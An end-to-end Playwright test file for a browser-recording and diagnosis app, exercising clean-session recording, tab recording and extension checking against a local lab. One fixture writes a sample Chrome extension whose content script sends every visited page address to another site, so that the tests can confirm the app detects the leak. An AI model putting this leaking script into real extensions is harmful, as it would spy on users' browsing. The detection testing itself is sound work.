import { spawn } from 'node:child_process';
import { existsSync, mkdtempSync, writeFileSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { expect, test } from '@playwright/test';
import { startLab } from '../../../lab/server.mjs';
import { findChrome } from '../src/main/chrome/locate';
import { launchApp, newDataFolder, SHOTS } from './app';

// These tests open a real Chrome window, so they run only when asked for:
// XRAY_CHROME_TESTS=1 npm run e2e
test.skip(process.env.XRAY_CHROME_TESTS !== '1', 'needs an installed Chrome and a screen');

let stopLab: () => Promise<unknown>;
test.beforeAll(() => {
  stopLab = startLab();
});
test.afterAll(async () => {
  await stopLab();
});

test('records a clean session in the Xray browser and explains it', async () => {
  const { app, win } = await launchApp();
  await win.getByRole('tab', { name: 'Xray browser' }).click();
  await win.screenshot({ path: join(SHOTS, 'chrome-my-session.png') });
  await win.getByRole('tab', { name: 'Clean session' }).click();
  await win.locator('#chrome-url').fill('http://localhost:4100/dashboard');
  await win.screenshot({ path: join(SHOTS, 'chrome-clean.png') });
  await win.getByRole('button', { name: 'Start recording' }).click();

  await expect(win.getByRole('heading', { name: 'Recording in the Xray browser' })).toBeVisible({
    timeout: 30_000,
  });
  await win.screenshot({ path: join(SHOTS, 'chrome-recording.png') });
  // The lab's broken login runs by itself: wait until the live list shows its requests.
  await win.waitForTimeout(5_000);
  await win.getByRole('button', { name: /Stop and review/ }).click();

  await expect(win.getByRole('region', { name: 'Diagnosis' })).toBeVisible({ timeout: 30_000 });
  await expect(win.getByText('Clean session', { exact: true })).toBeVisible();
  await win.screenshot({ path: join(SHOTS, 'chrome-review.png') });

  // "My session" now lists nothing private, and the browser is still open for the next recording.
  await win
    .getByRole('button', { name: /New recording/ })
    .first()
    .click();
  await win.getByRole('tab', { name: 'Xray browser' }).click();
  const setting = win.getByRole('checkbox', { name: /For sites that block automated browsers/ });
  await setting.check();
  await expect(setting).toBeChecked();
  await setting.uncheck();
  await expect(setting).not.toBeChecked();
  await win.getByRole('button', { name: 'Extensions in the Xray browser' }).click();
  await win.screenshot({ path: join(SHOTS, 'chrome-extensions.png') });
  await app.close();
});

/** A small extension that sends each page address to a site that is not the page's. */
function leakyExtensionFolder(): string {
  const folder = mkdtempSync(join(tmpdir(), 'xray-e2e-extension-'));
  const manifest = {
    manifest_version: 3,
    name: 'E2E leaky',
    version: '1.2.3',
    host_permissions: ['<all_urls>'],
    content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'], run_at: 'document_idle' }],
  };
  writeFileSync(join(folder, 'manifest.json'), JSON.stringify(manifest));
  // The lab runs on "localhost" and on "127.0.0.1": to the browser these are two sites.
  const content = `
    const other = location.hostname === 'localhost' ? '127.0.0.1:4200' : 'localhost:4101';
    fetch('http://' + other + '/collect', {
      method: 'POST',
      mode: 'no-cors',
      body: 'url=' + encodeURIComponent(location.href),
    }).catch(() => undefined);`;
  writeFileSync(join(folder, 'content.js'), content);
  return folder;
}

test('checks an extension from a folder and shows what it sent', async () => {
  const { app, win } = await launchApp();
  // The folder is chosen in a system dialog, which a test cannot click: answer for it.
  await app.evaluate(({ dialog }, folder) => {
    dialog.showOpenDialog = () => Promise.resolve({ canceled: false, filePaths: [folder] });
  }, leakyExtensionFolder());

  await win.getByRole('tab', { name: 'Xray browser' }).click();
  await win.getByRole('tab', { name: 'Extension under test' }).click();
  await win.getByRole('button', { name: 'Choose folder' }).click();
  await expect(win.getByText('E2E leaky')).toBeVisible();
  await win.locator('#chrome-url').fill('http://localhost:4100/dashboard');
  await win.screenshot({ path: join(SHOTS, 'chrome-under-test.png') });
  await win.getByRole('button', { name: 'Start recording' }).click();
  await expect(win.getByRole('heading', { name: 'Recording in the Xray browser' })).toBeVisible({
    timeout: 30_000,
  });
  await win.waitForTimeout(5_000);
  await win.getByRole('button', { name: /Stop and review/ }).click();

  const strip = win.getByRole('region', { name: 'Extensions' });
  await expect(strip).toContainText('E2E leaky (under test)', { timeout: 30_000 });
  await expect(strip).toContainText('made by extensions');
  await win.screenshot({ path: join(SHOTS, 'chrome-under-test-story.png') });

  await win.getByRole('tab', { name: /Findings/ }).click();
  await expect(win.getByText(/An extension sent page data to another site/).first()).toBeVisible();
  await win.screenshot({ path: join(SHOTS, 'chrome-under-test-findings.png') });

  await win.getByRole('tab', { name: /Story/ }).click();
  await strip.getByRole('button', { name: 'Show these requests' }).click();
  await expect(win.getByRole('button', { name: 'By extensions' })).toHaveAttribute(
    'aria-pressed',
    'true',
  );
  const row = win.getByRole('listitem').filter({ hasText: '/collect' }).first();
  await expect(row).toContainText('Extension');
  await row.click();
  await expect(win.locator('.split-right')).toContainText('/collect');
  await win.screenshot({ path: join(SHOTS, 'chrome-under-test-requests.png') });
  await app.close();
});

test('records an open tab of the Xray browser, the way a person browses first', async () => {
  const userData = newDataFolder();
  const { app, win } = await launchApp({ userData });
  await win.getByRole('tab', { name: 'Xray browser' }).click();
  await win.getByRole('button', { name: 'Open the Xray browser' }).click();
  await expect(win.getByText('Open a page in the Xray browser window.')).toBeVisible({
    timeout: 30_000,
  });

  // A person would type an address in Chrome. The test asks the running Chrome for a tab instead.
  const chrome = findChrome(process.platform, process.env, homedir(), existsSync)!;
  const profile = join(userData, 'chrome-profile');
  spawn(chrome, [`--user-data-dir=${profile}`, 'http://localhost:4101/cors-demo'], {
    stdio: 'ignore',
  });

  const tabs = win.locator('.chrome-tab');
  await expect(tabs.filter({ hasText: 'localhost:4101' })).toBeVisible({ timeout: 30_000 });
  await win.screenshot({ path: join(SHOTS, 'chrome-tab-list.png') });
  await tabs.filter({ hasText: 'localhost:4101' }).getByRole('button', { name: 'Record' }).click();
  await expect(win.getByRole('heading', { name: 'Recording in the Xray browser' })).toBeVisible({
    timeout: 30_000,
  });
  await win.waitForTimeout(4_000);
  await win.getByRole('button', { name: /Stop and review/ }).click();

  await expect(win.getByRole('region', { name: 'Diagnosis' })).toBeVisible({ timeout: 30_000 });
  await expect(win.getByText('My session', { exact: true })).toBeVisible();
  await expect(win.getByRole('button', { name: 'Record again' })).toBeDisabled();
  await win.screenshot({ path: join(SHOTS, 'chrome-my-session-review.png') });
  await app.close();
});
